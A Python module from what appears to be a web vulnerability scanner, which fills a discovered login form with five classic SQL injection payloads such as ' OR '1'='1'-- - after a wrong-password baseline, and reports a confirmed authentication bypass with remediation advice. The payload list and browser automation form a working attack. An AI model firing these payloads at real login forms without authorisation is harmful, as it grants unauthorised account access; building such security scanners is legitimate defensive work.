"""SQL injection authentication bypass: submits a discovered login form with
classic SQLi payloads (`' OR '1'='1'-- -`, `admin'-- -`, ...) in place of
real credentials, and confirms whether that actually logs in — proof of
real, unauthorized account access, not just "this field looks injectable".

Before trying any payload, first submits the same form with definitely-wrong
(non-SQLi) credentials as a negative control: a form that "succeeds" even on
a baseline wrong-password attempt isn't giving a trustworthy success signal,
so a payload "success" there wouldn't be real proof of anything — the
baseline must be denied for a later payload "success" to mean something.

Uses the browser (fill fields, click submit, observe the result) exactly
like core/auth.py's own login — see its module docstring for why a raw
HTTP POST isn't reliable here. Makes at most `len(_PAYLOADS) + 1` login
attempts against at most one candidate form: a real login form can lock
out or flag an account after repeated failures, so this stays bounded
rather than trying every known bypass payload.

Gated behind `ctx.active_forms` like every other scanner that submits POST
forms in this tool: a login attempt is a side-effecting POST, and this
makes several of them.
"""

from __future__ import annotations

import hashlib

from playwright.async_api import async_playwright

from cyberlens.core.auth import LOGIN_ERROR_MARKERS, LOGIN_SUCCESS_MARKERS, looks_like_login_form
from cyberlens.core.cvss import severity_from_score
from cyberlens.core.form_interaction import field_selector, find_submit_control, looks_successful
from cyberlens.core.models import Finding, PassedControl
from cyberlens.scanners.base import BaseScanner, ScanContext, ScannerOutput

_NAV_TIMEOUT_MS = 20_000
_ACTION_TIMEOUT_MS = 3_000
_SUBMIT_SETTLE_TIMEOUT_MS = 5_000

_BASELINE_USERNAME = "cyberlens-wrong-user"
_BASELINE_PASSWORD = "Cyberlens-Wrong-Pw-9f3a!"

_PAYLOADS = (
    "' OR '1'='1'-- -",
    "' OR '1'='1",
    "admin'-- -",
    '" OR "1"="1',
    "') OR ('1'='1'-- -",
)


class SQLiAuthBypassScanner(BaseScanner):
    name = "sqli_auth_bypass"

    async def run(self, ctx: ScanContext) -> ScannerOutput:
        output = ScannerOutput()

        if not ctx.active_forms:
            output.passed_controls.append(
                PassedControl(
                    label="SQLi authentication bypass not tested",
                    detail="Submitting login attempts requires --active-forms.",
                    scanner=self.name,
                )
            )
            return output

        candidate = next((f for f in ctx.discovered_forms if looks_like_login_form(f)), None)
        if candidate is None:
            output.passed_controls.append(
                PassedControl(
                    label="No login form found to test for SQLi authentication bypass",
                    detail="Run the `crawler` module first to discover a login form.",
                    scanner=self.name,
                )
            )
            return output

        try:
            async with async_playwright() as pw:
                try:
                    browser = await pw.chromium.launch(headless=True)
                except Exception as exc:
                    output.passed_controls.append(
                        PassedControl(
                            label="SQLi authentication bypass attempt skipped (no browser available)",
                            detail=f"A candidate login form was found at {candidate.page_url}, "
                            f"but no Playwright browser could be launched: {exc}",
                            scanner=self.name,
                        )
                    )
                    return output
                try:
                    await self._test_candidate(browser, candidate, output)
                finally:
                    await browser.close()
        except Exception as exc:
            output.passed_controls.append(
                PassedControl(
                    label="SQLi authentication bypass attempt failed",
                    detail=f"Interacting with {candidate.page_url} raised an unexpected "
                    f"error: {exc!r}",
                    scanner=self.name,
                )
            )

        return output

    async def _test_candidate(self, browser, candidate, output: ScannerOutput) -> None:
        baseline_result = await self._attempt(browser, candidate, _BASELINE_USERNAME, _BASELINE_PASSWORD)
        if baseline_result is None:
            output.passed_controls.append(
                PassedControl(
                    label="SQLi authentication bypass not tested",
                    detail=f"Could not complete a baseline login attempt on {candidate.page_url}.",
                    scanner=self.name,
                )
            )
            return

        if baseline_result:
            output.passed_controls.append(
                PassedControl(
                    label="SQLi authentication bypass not tested",
                    detail=f"{candidate.page_url}'s login form appears to grant access even to "
                    "definitely-wrong credentials — no reliable success/failure signal to test "
                    "a bypass payload against.",
                    scanner=self.name,
                )
            )
            return

        for payload in _PAYLOADS:
            if await self._attempt(browser, candidate, payload, payload):
                output.findings.append(self._finding(candidate, payload))
                return

        output.passed_controls.append(
            PassedControl(
                label="No SQLi authentication bypass confirmed",
                detail=f"Tested {len(_PAYLOADS)} classic SQLi payload(s) against "
                f"{candidate.page_url}'s login form (after a denied baseline attempt); "
                "none logged in.",
                scanner=self.name,
            )
        )

    async def _attempt(
        self, browser, candidate, username_value: str, password_value: str
    ) -> bool | None:
        """Returns True if the submission looks like a successful login, False if
        it looks denied, or None if the attempt itself couldn't be completed
        (unrelated to whether the login succeeded)."""
        context = await browser.new_context(ignore_https_errors=True)
        try:
            page = await context.new_page()
            try:
                await page.goto(candidate.page_url, timeout=_NAV_TIMEOUT_MS, wait_until="load")
            except Exception:
                return None

            filled_any = False
            for field in candidate.fields:
                locator = page.locator(field_selector(field)).first
                try:
                    if await locator.count() == 0:
                        continue
                    value = password_value if field.type == "password" else username_value
                    await locator.fill(value, timeout=_ACTION_TIMEOUT_MS)
                    filled_any = True
                except Exception:
                    continue
            if not filled_any:
                return None

            submit = await find_submit_control(page)
            if submit is None:
                return None

            original_url = page.url
            try:
                await submit.click(timeout=_ACTION_TIMEOUT_MS)
            except Exception:
                pass
            try:
                await page.wait_for_load_state("networkidle", timeout=_SUBMIT_SETTLE_TIMEOUT_MS)
            except Exception:
                pass

            final_html = await page.content()
            final_url = page.url
            return looks_successful(
                final_html, final_url, original_url, LOGIN_ERROR_MARKERS, LOGIN_SUCCESS_MARKERS
            )
        finally:
            await context.close()

    async def verify(self, ctx: ScanContext, finding: Finding) -> None:
        """Re-does the same login attempt with a fresh browser, independent of the one
        used during the initial scan — a real login succeeding is itself the proof, so
        reproducing it on a second, independent attempt is strong evidence against a
        one-off fluke (a page that happened to look logged-in for unrelated reasons)."""
        info = finding.verify_context
        if not info or "page_url" not in info:
            return

        candidate = next(
            (f for f in ctx.discovered_forms if f.page_url == info["page_url"]), None
        )
        if candidate is None:
            finding.verification_status = "error"
            finding.verification_note = "The login form is no longer among the discovered forms."
            return

        try:
            async with async_playwright() as pw:
                try:
                    browser = await pw.chromium.launch(headless=True)
                except Exception as exc:
                    finding.verification_status = "error"
                    finding.verification_note = f"No Playwright browser could be launched: {exc}"
                    return
                try:
                    succeeded = await self._attempt(browser, candidate, info["payload"], info["payload"])
                finally:
                    await browser.close()
        except Exception as exc:
            finding.verification_status = "error"
            finding.verification_note = f"Re-probe raised an unexpected error: {exc!r}"
            return

        if succeeded:
            finding.verification_status = "reproduced"
            finding.verification_note = "The same payload logged in again on an independent re-probe."
        else:
            finding.verification_status = "not_reproduced"
            finding.verification_note = (
                "The same payload did NOT log in on a second, independent attempt — the "
                "application's state may have changed (e.g. a lockout), or this was a "
                "transient result. Still shown below for manual review, not dropped "
                "automatically."
            )

    def _finding(self, candidate, payload: str) -> Finding:
        score = 9.8
        digest = hashlib.sha1(candidate.page_url.encode()).hexdigest()[:10]
        return Finding(
            id=f"sqli-auth-bypass-confirmed-{digest}",
            verify_context={"page_url": candidate.page_url, "payload": payload},
            poc_context={
                "action": candidate.action or candidate.page_url,
                "method": candidate.method or "post",
                "field_names": [field.name for field in candidate.fields],
                "payload": payload,
            },
            title="SQL Injection Authentication Bypass (Confirmed)",
            severity=severity_from_score(score),
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            cvss_score=score,
            cwe="CWE-89",
            description=f"Submitting the login form at {candidate.page_url} with the SQL "
            f"injection payload {payload!r} in place of real credentials logged in "
            "successfully. A baseline attempt with definitely-wrong (non-SQLi) credentials "
            "was denied first, so this isn't a form that simply accepts anything.",
            evidence=f"POST (via the login form) at {candidate.page_url} with username/"
            f"password = {payload!r} -> login succeeded. Baseline attempt with wrong "
            "credentials -> denied.",
            impact="An attacker can log in with no valid credentials at all — commonly as "
            "the first row the underlying query matches (often an administrator account), "
            "depending on how the application's login query is built.",
            remediation="Use parameterized queries/prepared statements for the authentication "
            "check — never build SQL by string-concatenating user input, even for login.",
            affected_endpoint=candidate.action or candidate.page_url,
        )
